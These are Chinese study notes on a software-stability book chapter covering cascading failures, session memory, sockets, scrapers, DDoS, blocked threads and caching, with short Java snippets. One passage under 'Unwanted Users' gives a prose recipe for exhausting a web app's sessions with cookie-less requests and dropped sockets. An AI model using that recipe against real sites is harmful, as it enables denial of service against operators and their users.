> （一层里的裂纹触发了调用层的裂纹 —— 因为我们画树是把根朝天倒着画的，**我们的问题也向上层“级联”。**）

> [!note] 结构背景
> - 过去讲 “three-tier”：Web 服务器 / 应用服务器 / 数据库服务器，搜索服务器摆在旁边；**现在一个 “应用” 由几十甚至几百个互联服务组成**，每个服务**自带数据库**，每个服务自身又是一小叠层，再连成更大的依赖层。
> - **每一个依赖都是一次故障级联的机会。**
> - **高 fan-in（调用者众多）的关键服务**会把问题广泛扩散 → **值得额外 scrutiny。**

| 裂纹“跨层跳跃”的机制 | 说明 |
|---|---|
| **资源池被抽干** | 下层故障 → 调用都卡住不返回 →**连接池**等资源池耗尽。**集成点没有超时，是制造级联失败的必然办法。** |
| **阻塞线程**（最常见） | 下层慢/挂 → 上层线程全部阻塞 |
| **过于激进的重试线程**（反直觉！） | 调用层拿到快速错误，**因历史先例**以为只是下层的偶发瞬时错误 → 重试。下层偶发的 race condition 确实会无缘无故抛错；但下层**没有提供足够信息区分瞬时错误和严重错误**。等下层真出问题（**交换机故障导致与数据库丢包**），调用层开始越来越狠地捶它。**下层越哀鸣，上层越吼“我让你有的哭！”并捶得更狠。最终调用层 100% 的 CPU 都用在向下层发调用和记录调用失败上。** —— 这里一个**断路器**会非常有帮助。 |
| **Speculative retries（投机性重试）** | 提供方变慢 → 调用方发出更多投机重试 → **在提供方已经很慢的时刻，调用方反而占用了更多线程** |

> [!warning] 全书最重要的一句对称性总结
> **Just as integration points are the number-one source of cracks, cascading failures are the number-one crack accelerator.**
> （正如集成点是头号**裂纹源**，级联失效是头号**裂纹加速器**。）
> **阻止级联失效，正是韧性的关键（the very key to resilience）。** 最有效的对抗模式：**断路器 Circuit Breaker + **超时** Timeouts。**

> [!tip] Remember This（三条）
> 1. **Stop cracks from jumping the gap.** —— 系统一定会调用其他企业系统，**确保它们挂了你还能站着**。
> 2. **Scrutinize resource pools.** —— 级联失败常常源于某个资源池在调用都不返回时被耗尽。**安全的资源池永远限制线程等候检出资源的时间。**
> 3. **Defend with Timeouts and Circuit Breaker.** —— 级联失败总是发生在别的事情已经出错之后；断路器让你**不再向出问题的集成点发调用**，超时保证你**能从对该集成点的调用中回来**。

---

#### 4.4 Users（p51）

> [!abstract] 一句话
> **“Users are a terrible thing. Systems would be much better off with no users.”**（半开玩笑 —— 用户诚然带来大量风险，但他们正是系统存在的理由。）
> 用户在系统于悬崖边摇摇欲坠时，**总能扮演那只落在引擎盖上的海鸥**。**更糟的是，调用我们的其他系统会像终结者军团一样无情推进**，完全不同情我们离崩溃有多近。
> **Session 是 Web 应用的阿喀琉斯之踵。**

##### 4.4.1 Traffic（p51）

> [!note] 容量定义（必背）
> **“Capacity” is the maximum throughput your system can sustain under a given workload while maintaining acceptable performance.**
> → **当一个事务执行得太久，就意味着需求超过了容量。**
> 系统内部还有更硬的极限。**越过这些极限就会制造裂纹，而裂纹在压力下总是传播得更快。**

> [!warning] 云的提醒
> 如果在云上跑，**autoscaling 是你的朋友。但要当心！让有 bug 的应用自动扩容很容易烧出巨额账单。**

##### 4.4.2 Heap Memory（p52）

> [!info] 建议复习原书图表：第 52 页 - 图 4-6 会话生命周期
> 一句话概括：First Request → Last Request → **Dead Time（最后一次请求到会话超时之间的死时间）** → Session Timeout。
> **核心结论：在 Dead Time 里会话仍然占用宝贵内存** —— 你放进 session 的每个对象都白占着字节，不能用去服务别的用户。

> [!note] 内存短缺时会发生什么（由轻到重）
> 1. 最轻：给用户抛 **OOM 异常**；
> 2. 更糟：**连日志系统都记不下这个错误** —— 如果没有内存来创建日志事件，**就什么都没记录**。
> 3. > “ 顺带一句，**这是除了日志文件抓取之外还要做外部监控的有力论据。** ”
> 4. 结果：**一个“本应可恢复”的低内存状况会迅速演变成严重的稳定性问题。**

> [!tip] 会话瘦身原则
> - **尽可能少放东西进内存 session。** 反面示例：**为了分页而把整套搜索结果放进 session** —— 更好的做法是**每一页结果都重新去问搜索引擎**。
> - 放进 session 的**每一个 bit 都要假定它可能永不再被使用**：它可能**白占未来三十分钟的内存**并把系统置于风险中。

> [!note] 利器：**Weak / Soft Reference（内存多时用缓存，内存紧时被回收）**
> | 语言 / 库 | 名称 |
> |---|---|
> | C# | `System.WeakReference` |
> | Java | `java.lang.ref.SoftReference` |
> | Python | `weakref` |
>
> 基本思想：弱引用持有另一个对象（**payload**），**但只在垃圾收集器需要回收内存之前持有**。
```java
MagicBean hugeExpensiveResult = ...;
SoftReference ref = new SoftReference(hugeExpensiveResult);
session.setAttribute(EXPENSIVE_BEAN_HOLDER, ref);
```
>
> **四条使用约束（必须记住）**：
> 1. **这不是透明的改动** —— getter 必须意识到这层间接。
> 2. 也可以考虑用**第三方/开源缓存库**（内部用弱引用回收内存）。
> 3. **唯一的通常保证是：弱可达对象会在 OOM 发生之前被回收。** 至于**何时回收、回收多少、放过多少**，完全由 GC 决定 —— 你必须仔细读运行时的文档。
> 4. ⚠️ **被 GC 掉的是 payload 对象，而不是弱引用本身。** 因为 GC 随时可能取走 payload，**调用方必须能优雅处理 payload 消失**：重新计算那个昂贵结果、把用户重定向到其他活动、或采取任何保护性动作。
>
> **作者结论**：弱引用是应对内存状况变化的有用手段，**但也增加了复杂度。能不放 session 就别放。**

##### 4.4.3 Off-Heap Memory, Off-Host Memory（p54）

> [!note] 思路：把每用户内存**外包到另一个进程**，而不是放在自己 heap（服务器进程地址空间）里。
> | 工具 | 定位 |
> |---|---|
> | **Memcached**（www.memcached.org） | 内存键值存储，可放在别的机器上或分布在多台机器上 |
> | **Redis**（www.redis.io） | 一种快速的**「数据结构服务器」**，位于**缓存与数据库之间**；很多系统用 Redis 存 session 数据，而不是放内存或关系库 |
>
> **权衡本质：可寻址内存总量 ↔ 访问延迟。** 这就是**内存层次（memory hierarchy）**的概念 —— 按**大小与距离**排序：
> $$\text{registers} \rightarrow \text{cache} \rightarrow \text{local memory} \rightarrow \text{disk} \rightarrow \text{tape}$$
> - 一方面：**网络已经快到「别人的内存」可能比本地磁盘更快访问** —— 做一次远程调用取值好过从存储读。
> - 另一方面：**本地内存仍然快于远程内存。**
> - **没有放之四海而皆准的答案。**

##### 4.4.4 Sockets（p54）

> [!note] 每个活动请求对应一个打开的 socket；操作系统会给入站连接分配一个 **ephemeral（临时）端口**表示连接的接收方。

| 项目 | 数值 |
|---|---|
| TCP 包结构中**端口号长度** | **16 bit → 最大 65535** |
| **IANA 建议的 ephemeral 端口范围** | **49152 – 65535** → 服务器**最多同时打开 16,383 个连接** |
| 若机器专用于你的服务，可把范围放宽到 **1024 – 65535** | **最多 64,511 个连接** |
| 现实中 | **有些服务器在处理 100 万以上并发连接**；有人在向**单台 1000 万连接**推进 |

> [!question] 只有 64,511 个端口，怎么可能有 100 万连接？
> **答案：虚拟 IP 地址。** 操作系统把**额外的 IP 绑定在同一个网卡上**，每个 IP 都有自己的端口范围 —— **要处理那个数量级的连接，总共需要 16 个 IP 地址**（$16 \times 65536 \approx 1.05\times10^6$）。
> **这不是小事**：应用大概率要改造以便**监听多个 IP**、并能**公平处理各 IP 上的连接而不饿死某个 listen queue**；100 万连接还需要**大量内核缓冲区**；并且要花时间学习操作系统的 **TCP tuning 参数**。

##### 4.4.5 Closed Sockets（p55）

> [!note] **TIME_WAIT** 是 socket 关闭后被 TCP 栈移动到若干个终止状态之一，期间的**延迟期**在该 socket 可被新连接复用之前。
> “ It’s there as part of TCP’s defense against **bogons**. No, really. Bogons. I’m not making this up. ”
>
> **bogon（流浪包）**：一个因低效路由而迟到、可能乱序、**在连接关闭之后才到达**的包。如果 socket 被过快复用，一个 bogon 可能带着**恰好正确的 IP 地址 + 目标端口 + TCP 序列号**抵达，从而被当作新连接的合法数据接收 —— **本质上就是旧连接的一小段数据出现在了新连接的中途。**

> [!tip] 实践建议
> bogon 在整个 Internet 上是**真实但轻微**的问题；但**在你的数据中心或云基础设施内部不太可能是问题**。因此 —— **你可以把 TIME_WAIT 间隔调低，尽快把端口拿回来用。**

##### 4.4.6 Expensive to Serve（p56）

> [!note] 有些用户远比别人“昂贵”—— 讽刺的是，**这恰好是你最想要的那种用户。**
> | 用户类型 | 成本 | 说明 |
> |---|---|
> | **浏览型**（看几页、搜一下就走） | **最容易 Serve**，且是绝大多数 | 内容通常可缓存（⚠️ **见下方关于缓存的交叉引用勘误**）；通常**不涉及外部集成点**；最多做点个性化、点击流跟踪 |
> | **真买家**（checkout） | **最贵** | 除非你买断了 one-click checkout 专利，结算大概要 **4–5 个页面** —— 这已经抵得上典型用户**整个会话**的页面数；还要叠加多个麻烦的集成点：**信用卡授权、销售税计算、地址标准化、库存查询、物流** |

> [!warning] 一个易被忽略的传导
> 买家变多**不只是**给前端系统增加稳定性风险，**也会把后端/下游系统置于风险之中**（见 4.6 Unbalanced Capacities, p75）。**提升转化率对损益表是好事，但对系统绝对是苦事。**

> [!info] 交叉引用提示
> 正文写 “however, see **Use Caching, Carefully, on page 67**, for important cautions about caching” —— 这是本书第 67 页一个**边栏（sidebar）**，不在目录中。**本笔记把它作为 §4.5.2 收录**（它出现在 Users > Expensive to Serve 正文之后），核心内容是：**所有应用层缓存的最大内存用量必须可配置**、必须监控**命中率**、缓存本身应使用**弱引用**、必须有**失效策略**且失效时要小心触发 **Dogpile**。

> [!tip] 怎么办？（没有捷径）
> **对昂贵用户没有有效的防御手段。** 他们不是直接的稳定性风险，但**他们带来的压力提升了触发其他地方裂纹的概率**。作者**不建议**把他们挡在系统外（他们才是产生营收的人）。
> **最好的办法是激进地测试（test aggressively）：**
> 1. 识别你**最昂贵的事务**；
> 2. 把它们**在负载测试里的占比翻倍或三倍**；
> 3. 例：零售系统期望 **2% 转化率**（这大约是零售业界标准），那么负载测试应该按 **4%、6%、10%** 来测。
>
> **为什么不用 100% 转化率测？** 作为**稳定性测试**不坏，但**不要**用它来规划常规生产容量：**按定义这些是最贵的事务，真实平均压力必然小于这个测试产生的压力。** 若建成“只处理最贵事务”的系统，**你会在硬件上多花十倍的钱。**

##### 4.4.7 Unwanted Users（p57）

> [!abstract] 两类“不想要的用户”
> ① **无意的**（配置错误的代理、劣质爬虫）；② **故意的**（ Competitive intelligence 公司的价格爬虫）。后者接下来说。

###### 真实案例：配置错误的代理服务器（p57）

> [!note] 现象链
> - 某代理开始**反复重放某用户最后请求的 URL**。作者靠 cookie 识别出用户会话，**回溯到注册用户本人**，日志显示**用户本身是合法的**。
> - **用户最后一次请求之后 15 分钟**，该请求开始在日志里反复出现；起初**每 30 秒一次**，然后**不断加速**；**十分钟后达每秒 4–5 个请求**。
> - **关键**：这些请求**带了用户的标识 cookie，但没带 session cookie** → **每个请求都创建新会话**。**看起来非常像 DDoS —— 只不过来自某一个地点的某一台代理服务器。**

> [!warning] “想把几乎任何动态 Web 应用搞垮？照这个做”
> 1. 从站点挑一个**深层链接**；
> 2. **不带 cookie** 反复请求它；
> 3. **不要等响应** —— 请求一发出就**断掉 socket 连接**。
>
> 为什么有效：
> - **Web 服务器永远不会告诉应用服务器“最终用户已经不再听了”。** 应用服务器只是继续处理请求，然后把响应发给 Web 服务器，后者把它倒进 bit bucket。
> - 与此同时，**100 字节的 HTTP 请求会让应用服务器创建一个会话（可能消耗几千字节内存）**。
> - **即使一台宽带上的台式机，也能在应用服务器上生成数十万个会话。**

> [!note] 雪上加霜的真实业务代码
> 业务想知道“最忠诚客户多久回来一次” → 开发者写了个拦截器，**只要用户 profile 从数据库加载到内存就更新 “last login” 时间**。
> 会话洪水中每个请求都**像是新的登录** → 加载 profile + 试图更新 “last login”。
> > “ **想象 100,000 个事务同时试图更新同一个数据库同一张表的同一行** —— 有人一定会被**死锁**。只要一个持有用户 profile 行锁的事务卡住（因为它在等**另一个资源池**的连接），**该行上的所有其他数据库事务就被阻塞**。很快，**每一个请求处理线程都被这些假登录占死 → 站点就此宕机。** ”
>
> **两个 pool 互相等待 —— 这是典型的「跨资源池死锁」，在 CF 案例里也见过同一身影。**

###### 寄生虫产业：Competitive Intelligence（p58）

> [!note] 存在一个**靠消耗他人网站资源为生的寄生虫产业**（统称 competitive intelligence 公司），**一次一个网页地把数据从你的系统里吸出来**。
> 它们的辩护：这与超市派人拿清单和写字板去竞争对手店里没区别。
> **区别在于速率**：以它们请求页面的速率，更像是**派一营的人拿着写字板进店**，把过道挤得真正顾客挤不进来。
> **更糟**：**这些快速 but screen scraper 不遵守 session cookie** —— 如果你没用 URL rewriting 跟踪会话，**每请求一个新页面就创建一个新会话**。像 flash mob 一样，**容量问题很快就变成稳定性问题：“这一营比价员能把这家店真的踩倒。”**

> [!note] robots.txt 的真相
> - `robots.txt` 挡住**合规机器人**很简单 —— 但**机器人必须先来取这个文件并选择尊重你**。这是**一种社会约定（social convention）—— 连标准都不是，绝对不可强制**。
> - 有些站点按 **user-agent header** 重定向 robots/spiders：最好的做法是**引到一份静态商品目录副本**，或**生成不带价格的页面**（既可被大搜索引擎收录，又不暴露价格 → 从而可以**个性化定价、跑试用活动、按地区或人群做市场测试**）；最差的做法是**把 agent 送进死胡同**。
> > **“因此，最有可能尊重 robots.txt 的机器人，恰恰是那些可能真的给你带来流量（和营收）的；而那些吸血的，完全无视它。”**

> [!tip] 作者见过有效的**只有两条路**
> | 路径 | 做法 |
> |---|---|
> | **技术** | 识别出爬虫后**直接从网络层面屏蔽**。用 CDN（如 **Akamai**）可以让它提供此服务；否则在**外层防火墙**上做。**有些爬虫是“诚实”的**：请求来自**有真实反向 DNS 记录的合法 IP** —— 这时 **ARIN（www.arin.net）是你的朋友**，屏蔽很容易。另一些**伪造源地址、从几十个不同地址发请求**，甚至**每次请求轮换 user-agent 字符串**。识别信号：**同一个 IP 在五分钟内声称“Windows 上的 IE”“Mac 上的 Opera”“Linux 上的 Firefox”** —— 可能是 ISP 级 supersquid 或虚拟机群，但如果**还在顺序遍历整个商品品类**，就更可能是爬虫。<br>⚠️ **你可能最终要屏蔽相当多的子网，因此请定期让旧的 block 过期，以保持防火墙性能良好。这是一种形式的**断路器**。** |
> | **法律** | 写明 **terms of use**，规定内容仅供**个人或非商业目的**使用；爬虫一来就让律师上。（**显然前提是你有足够的法务火力去有效威慑他们。**） |
>
> **两者都不是永久方案。就当它是灭虫（pest control）——一旦停下，虫害就会回来。**

###### Session Tracking sidebar（p58）

> [!note] 为什么 session 这么脆弱 —— HTTP 的身世
> - “ HTTP is a singularly unlikely protocol. ” —— 它**无状态**：对服务器而言，每个请求者都从旋涡迷雾中冒出来喊一句 “GET /site/index.jsp”，得到回答后又**连句谢谢都没有**地消失回雾里。**再次出现时，服务器在完全平等的无知中认不出它来。**
> - **Netscape** 的人想出办法把一小段数据嫁接进协议 —— 叫 **cookie**（“并没有什么令人信服的理由”）。初衷是在客户端和服务端来回传递状态。这一聪明的 hack 带来了**个性化门户**（当年是大事件）和购物网站。
> - **安全意识**很快指出：**未加密的 cookie 数据可以被恶意客户端操纵** → 因此 cookie **要么不含真实数据，要么必须加密**。同时高流量站点发现**在 cookie 里传真实状态会消耗昂贵带宽和 CPU** —— **加密 cookie 直接出局**。
> - 于是 cookie 退化为**只放一小段数据**：一个**持久 cookie** 用来标记用户，或一个**临时 cookie** 用来标识会话。
> - **session 是一个让应用构建更容易的抽象**：用户真正发来的只是一串 HTTP 请求。**没有 “begin a session” 请求，也没有 “session finished” 请求**（反正 Web 服务器也不能信任这样的指示）。
> - **session 的全部意义就是把数据缓存在内存里。** 早期 CGI 每次请求 fork 一个新进程（通常是 Perl 脚本），不需要 session —— **“没有什么比 ‘fork, run, and die’ 模型更安全的了”**。为了更高吞吐量，人们转向**长驻应用服务器**（Java 应用服务器、`mod_perl` 的长驻 Perl 进程）→ 请求之间可以缓存状态、减少数据库访问 → 于是需要用 cookie 标识会话。应用服务器把它包装成**类似 Map / Dictionary 的编程接口**。
> - ⚠️ **隐形机械装置的问题在于被滥用时会错得很离谱。** 例子：**自制的购物 bot 不处理 session cookie** → 每个请求都创建新会话；**如果 Web 服务器被配置为把每个 URL 都问一遍应用服务器**（而不只是 mapped context 内的），那么**对不存在页面的请求也会创建 session**。

##### 4.4.8 Malicious Users（p60）

> [!note] 两类攻击者
> | 类型 | 特征 | 应对 |
> |---|---|---|
> | **真正天才的 cracker**（“advanced persistent threat”） | 能分析你的防御、开发定制攻击、不留痕迹地渗透。**幸而极其罕见。** | **一旦被此类实体盯上，你几乎一定会被攻陷。** 请查阅严肃的安全专著；作者明确表示**除此外给不出可靠建议**（涉及**执法与取证证据**的深水区） |
> | **script kiddies**（绝大多数） | **别被这个可爱名字骗了 —— 他们危险在于 sheer numbers（数量 sheer）。** 被真正 cracker 盯上的概率很低，但**你的系统此刻大概正在被 script kiddies 探测** | 本书只讨论**安全与稳定性在系统/软件架构层面的交集** |

> [!warning] DDoS —— 稳定性的主要威胁
> - **botnet** 主机通常是**被攻陷的 Windows PC**；**随着 IoT 起飞，这个群体会多样化到恒温器与电冰箱。** 失陷机器上的 daemon 会轮询某个控制通道（**IRC，甚至是定制的 DNS 查询**）获取主控指令。
> - **botnet 已是暗网的大生意**，提供**pay-as-you-go 服务，成熟程度不亚于任何云**。
> - **几乎所有攻击都是「针对应用层」而不是把网络带宽打满。** → **迫使你自己的出站带宽饱和**，一方面拒绝了对合法用户的服务，另一方面**产生巨额带宽账单**。
> - **session 管理仍然是服务端 Web 应用最脆弱的点**；应用服务器在 DDoS 下格外脆弱 —— **带宽被打满甚至可能还算不上你最糟的问题。**
> - 对策：**专用的断路器** 可以**限制任何特定主机造成的破坏**，同时也有助于防御**非恶意的流量洪水**。
> - 网络设备厂商都有 DDoS 检测与缓解产品；**正确配置与监控这些产品至关重要。最好先在 “learning” 或 “baseline” 模式下至少跑一个月**，以理解你正常的、周期性的流量模式。

> [!note] Remember This
> **Users consume memory.** —— 每个用户的会话都要占一些内存；**最小化这部分内存以提升容量**。
> > **“Use a session only for caching so you can purge the session’s contents if memory gets tight.”**
> > **会话只用来做缓存** —— 这样内存紧张时你可以直接清空会话内容。

---

#### 4.5 Blocked Threads（p62）

> [!abstract] 一句话
> **托管运行时语言（C#、Java、Ruby）几乎从不真的崩溃 —— 但解释器还在跑，应用却可能已经完全死锁、什么有用的事都不做。** 这就是 navel-gazing（对着自己的肚脐眼发呆）：**一个愉快的解释器 + 每一个线程都在等待戈多。**
> **“我处理过的绝大多数系统故障都不是彻底崩溃。进程跑啊跑，但什么也做不了 —— 因为每一个可用于处理事务的线程都阻塞在某个不可能到来的结果上。”**

> [!note] 背景
> - 作者还记着当年 C 里一个野指针能把整台机器变成“凝视肚脐的一堆废土”的日子（**还记得 Amiga 的 “Guru Meditation” 错误吗？**）。
> - **多线程让应用服务器足以撑起 Web 上最大的站点，同时也引入了并发错误的可能性。**
> - 离开 “fork, run, and die” 执行模型带来**高得多的容量**，但也引入了新的稳定性风险。
> - 推荐书目（给 Java 程序员）：**《Java Concurrency in Practice》[Goe06]，Brian Goetz —— “你真正需要的唯一一本 Java 书”。**

> [!warning] “crashed” 与 “hung” 的争论没有意义
> 作者大概解释过一百遍“系统崩溃了”和“系统挂住了”的区别，最后放弃了 —— **这是只有工程师才在意的区分**，就像物理学家试图解释双缝实验里光子去了哪里。
> **唯一真正重要的可观测量是：系统到底能不能处理事务。** 业务赞助方会把这个问题表述成：**“它还在赚钱吗？”**
> 对用户来说，**一个不能用的系统和地上一个冒烟的弹坑没区别。** “服务器进程还在跑”这个简单事实，帮不了用户完成工作、买到书、查到航班。

> [!tip] 因此作者坚决主张：内部监控必须配外部监控
> | 类型 | 手段 | 局限 |
> |---|---|
> | **内部监控** | 日志文件抓取（log scraping）、进程监控、端口监控 | **服务器进程在跑 ≠ 系统可用** |
> | **外部监控** | **一个放在别处（不要放在同一个数据中心）的 mock client**，定期跑**合成事务（synthetic transactions）** | **它体验到的是和真实用户一样的视图。若它处理不了合成事务，就一定有问题 —— 不管进程在不在。** |
> | **指标** | “成功登录数”“失败信用卡数”等计数器 | **能在告警响起之前很久就暴露问题** |

> [!note] 阻塞线程的发生点（三处）
> ① 从**连接池**里检出资源；② 处理**缓存或对象注册表（object registry）**；③ 调用外部系统。
> - 如果代码写得**正确**，两个或多个线程争同一个临界区时会**偶尔**阻塞 —— 这是正常的；只要你能力够，总能保证线程**最终**解除阻塞。**“如果这说的就是你，那你属于技术高超的少数派。”**
>
> **为什么难以在开发期发现（四个部分）**：
> 1. **错误条件和异常组合太多，无法穷举测试**；
> 2. **意外交互**会在原本安全的代码里引入问题；
> 3. **时序至关重要** —— 挂死概率随并发请求数上升；
> 4. **开发者从来不会拿 10,000 个并发请求打自己的应用。**

> [!warning] 结论 + 两条设计建议
> **不能靠“把它测出来”。** 最好的办法是**精心炮制代码**：使用**一小撮已知模式的原语**（primitive）；最好是**下载一个经过锤炼、已被验证的库**。
> - **作者坚决反对自研连接池类**：“做一个可靠、安全、高性能的连接池永远比你想象的难。” 一旦你还要按 *Designing for Transparency（p164）* 暴露指标，自研连接池**就从有趣的大一 CS 练习变成了苦役**。
> - **如果你发现自己在给领域对象的方法加 synchronized，应该重新考虑设计** —— 想办法让**每个线程拿到该对象自己的副本**。两条理由：
>   ① 若你同步是为了保证数据完整性，那么**一旦运行在多台服务器上，应用就会崩** —— 反正有别的服务在改数据，内存一致性没有意义；
>   ② **请求处理线程永不互相阻塞时，应用扩展性更好。**
> - **优雅解法：让领域对象成为不可变（immutable）对象** —— 用于查询和渲染；要改变状态时，通过**构造并发出一个 “command object”** 来做。这种风格叫 **Command Query Responsibility Separation（**CQRS**）**，它很好地规避了大量并发问题。

##### 4.5.1 Spot the Blocking（p64）

> [!question] 你能看出下面这段里哪一行会阻塞吗？
```java
String key = (String)request.getParameter(PARAM_ITEM_SKU);
Availability avl = globalObjectCache.get(key);
```
> **调用代码里没有任何东西告诉你这两次调用里哪一个是阻塞的。** 事实上 `globalObjectCache` 实现的那个接口**也没有提到同步**。

> [!warning] 语言层面的陷阱（违反 Liskov 替换原则）
> - **Java**：子类可以把超类/接口中未声明 synchronized 的方法**声明为 synchronized**；**C#**：子类可以把方法标注为**对 `this` 同步**。两者都不被推荐，但**作者在生产代码里都见过**。
> - **Liskov 替换原则（Liskov substitution principle, [LW93]）**：对类型 T 的对象为真的任何性质，对 T 的任意子类型的对象也应成立。（即：基类无副作用的方法，派生类也应无副作用；基类抛异常 E，派生类也只能抛 E 或其子类。）
> - **作者吐槽**：Java 和 C# 不允许违反替换原则的其他情形，**所以他不明白为什么唯独允许这一条**。
> - **根本原因：函数式行为可组合，并发性却不可组合。** → 子类加 synchronized 之后，**你无法透明地用同步子类实例替换超类实例**。“这看起来像吹毛求疵，但可能至关重要。”
>
> 基类实现（注意 `synchronized`）：
```java
public synchronized Object get(String id) {
    Object obj = items.get(id);
    if(obj == null) {
        obj = create(id);
        items.put(id, obj);
    }
    return obj;
}
```
> 这里的 synchronized 之所以“能工作”，是因为**测试用例都很快返回**。

> [!abstract] 真实案例：`RemoteAvailabilityCache` —— 教科书设计，灾难性失效
> **业务背景**：系统需要查询商品的**门店现货（in-store availability）**，这需要向远端库存系统发**几秒钟**才能完成的昂贵查询。
> - 已知结果**至少 15 分钟有效**；
> - 将近 **25%** 的库存查询落在当周的 “**hot items**” 上；
> - 最坏情况下对那个**容量不足、过劳**的库存系统**多达 4,000 个并发请求**；
> - 于是开发者决定把 `Availability` 对象缓存起来，采用 **read-through cache**（命中返回缓存对象；未命中则查询→缓存→返回），通过继承 `GlobalObjectCache` 并覆写 `get()`，成为 *Pattern Languages of Program Design 2* [VCK96] 中描述的 **caching proxy**；甚至还给缓存项加了时间戳以便过期。
>
> **“这是一个优雅的设计，但还不够。”**
> 问题与功能无关 —— 功能上 `RemoteAvailabilityCache` 是件好作品；**但在压力之下它有恶毒的失效模式**：
> 1. 库存系统容量不足（见 4.8 Unbalanced Capacities, p75）→ 前端一忙，后端就被请求淹没 → 最终**崩溃**；
> 2. 此时**任何调用 `RemoteAvailabilityCache.get()` 的线程都会阻塞** —— 因为**有唯一一个线程正在 `create()` 里等待一个永远不会到来的响应**；
> 3. > “ There they sit, **Estragon and Vladimir**, waiting endlessly for **Godot**. ”（呼应本书 Ch12 的标题 —— 等待戈多。）
>
> **这个例子展示了这些反模式如何恶毒地互相作用来加速裂纹生长**：失效条件由**阻塞线程 + 失衡容量**共同创造；**集成点缺少超时**使某一层的故障变成**级联失效**；最终这套组合力拖垮了整个站点。
>
> > **“没有任何人把这个失效模式设计进组合系统，但也没有人把它设计出去。”**
> > 业务赞助方听到“如果不能查门店取货可用性，站点就该崩溃吗？”会笑；架构师/开发者会说“当然不会”；甚至 `RemoteAvailabilityCache` 的作者也想不到。

##### 4.5.2 Use Caching, Carefully（p67，边栏）

> [!abstract] 缓存的正确用法与陷阱
> 缓存是对性能问题的强力回应 —— 能减少数据库负载、把响应时间压到没有缓存时的几分之一。**但被滥用时，缓存会创造新问题。**

| 规则 | 说明 |
|---|---|
| ① **最大内存用量可配置** | **所有应用层缓存的最大内存用量都应当是可配置的。** 不限制最大内存的缓存最终会吃掉系统可用内存 → **GC 会花越来越多时间试图回收足够内存来处理请求** → 缓存**反而造成严重减速** |
| ② **监控命中率** | 命中率很低说明**缓存没有买到任何性能收益，甚至可能比不缓存更慢。** **把东西放进缓存是一个赌注：生成一次的成本 + 哈希与查找的成本 < 每次要用时生成的成本。** 如果某个对象在服务器一生中只被用过一次，缓存它毫无帮助 |
| ③ **别缓存生成很便宜的东西** | 作者见过内容缓存里有**几百个只包含一个空格字符的缓存项** |
| ④ **缓存本身用弱引用持有被缓存项** | 内存紧张时 GC 允许收割**只被弱引用可达**的对象 → **用弱引用的缓存会帮助 GC 回收内存，而不是妨碍它** |
| ⑤ **每个缓存都必须有失效策略** | 任何缓存都有**脏数据风险**。策略选择对容量影响巨大：实例只有 **10–12 个**时**点对点通知**很好用；**上千个实例**时点对点单播就无效了，需要看**消息队列**或**某种多播通知** |
| ⑥ ⚠️ **失效时要小心触发 Database Dogpile** | “ When invalidating, be careful to avoid the **Database Dogpile** (see Dogpile, on page 78.) ” |

##### 4.5.3 Libraries（p67）

> [!warning] 库是阻塞线程的著名来源 —— **无论开源还是厂商代码**
> 许多作为“服务客户端”的库**在库内部自己做资源池**。**出问题时常常让请求线程永远阻塞**，而且**从不允许你配置失效模式**（例如所有连接都在等一个永远不会来的回复时该怎么做）。
>
> | 类型 | 对策 |
> |---|---|
> | **开源库** | 你可能有时间/技能/资源去找到并修复；更好的是**先翻 issue 日志**，看看别人是否已经替你干过苦活 |
> | **厂商代码** | 只能自己**动手试**：它在正常条件下如何表现？在压力下如何表现？**例如：所有连接都被耗尽时它做什么？** 另外，**值得花点时间去敲打厂商，让他们提供更好的客户端库** |
> | **实在不能设超时** | 复杂兜底：用**返回一个 future 的调用包住这个库**。内部用你自己的**工作线程池**：调用方要执行危险操作时，由某个工作线程去发真实调用；及时完成就把结果投递到 future；**超时则请求处理线程放弃这次调用**（即便工作线程最终可能会完成）。<br>> ⚠️ **“Once you’re in this territory, beware. Here there be dragons.”** 走太远你会发现自己**给整个客户端库写了一个响应式包装器** |

> [!note] 收尾提醒
> **阻塞线程往往就出现在集成点附近。** 若集成点远端失效，这些阻塞线程会**迅速引发连锁反应**。**阻塞线程 + 慢响应可以形成一个正反馈回路**，把一个微小问题放大成全面失效。

> [!tip] Remember This（五条）
> 1. **Recall that the Blocked Threads antipattern is the proximate cause of most failures.** —— 应用失效几乎总是以某种方式与阻塞线程相关，包括常见的**“逐渐变慢”**与**“挂死服务器”**；它进一步导致**连锁反应**与**级联失效**。
> 2. **Scrutinize resource pools.** —— 尤其数据库连接池。**数据库里的死锁会让连接永久丢失，不正确的异常处理同样会。**
> 3. **Use proven primitives.** —— 自己动手撸一个 producer/consumer 队列看起来很简单 —— **其实不然**。任何并发工具库的测试量都比你刚写的队列多得多。
> 4. **Defend with Timeouts.** —— **你无法证明代码里没有死锁，但你可以确保没有死锁会永远持续。** 避免使用无条件等待版本的函数调用，使用**带超时参数**的版本。**永远使用超时 —— 即使这意味着你需要更多错误处理代码。**
> 5. **Beware the code you cannot see.** —— 第三方代码的阴影里藏着各种问题。自己测试它。**只要可能就获取并研究它的代码以发现惊喜和失效模式。** 正因如此，**你可能更偏好开源库而不是闭源库。**

---

#### 4.6 Self-Denial Attacks（p69）

> [!abstract] 一句话
> **“Self-denial is only occasionally a virtue in people and never in systems.”** —— 自我拒绝描述的是**系统（或包含人的扩展系统）与自己作对**的任意情形。

> [!note] 经典形式：营销邮件
> 给“精选用户群”发一封含特权信息或优惠的邮件。这类东西的传播速度**比 Anna Kournikova 木马还快**（年纪够大的话：**Morris 蠕虫**）。
> **任何面向 1 万用户的特惠，必然吸引到数百万。** —— **联网的羊毛党能在毫秒级发现并分享一个可复用的优惠券码。**

> [!warning] 真实案例：Xbox 360 预购与“gone in sixty seconds”
> 背景：Xbox 360 刚开始接受预订，需求显然远超供给。
> | 失误 | 后果 |
> |---|---|
> | 某大型电子零售商发了封推广预订的邮件，**贴心地写明了预订开放的确切日期与时间** | 邮件当天就上了 **FatWallet、TechBargains** 等捡便宜大战站 |
> | 邮件里**还包含了一个深层链接，它意外地绕过了 Akamai** | **保证每一个图片、JavaScript 文件、样式表都直接从源服务器拉取** |
> | 结果 | **在约定时间前一分钟，整个站点像新星一样亮起，然后变黑。六十秒内就没了。** |
>
> > “ Everyone who has ever worked a retail site has a story like this. ” —— 【 Fort Worth 】：优惠券码被复用一千次；某个定价错误让单个 SKU 的下单量等于其他所有商品之和。
> > **Paul Lord 名言：“Good marketing can kill you at any time.”**

> [!note] 机器造成的自我拒绝（不总是营销部背锅 —— 虽然我们都很想甩锅给他们）
> **在存在共享资源的水平层里，一个 rogue 服务器可能伤害所有其他服务器。**
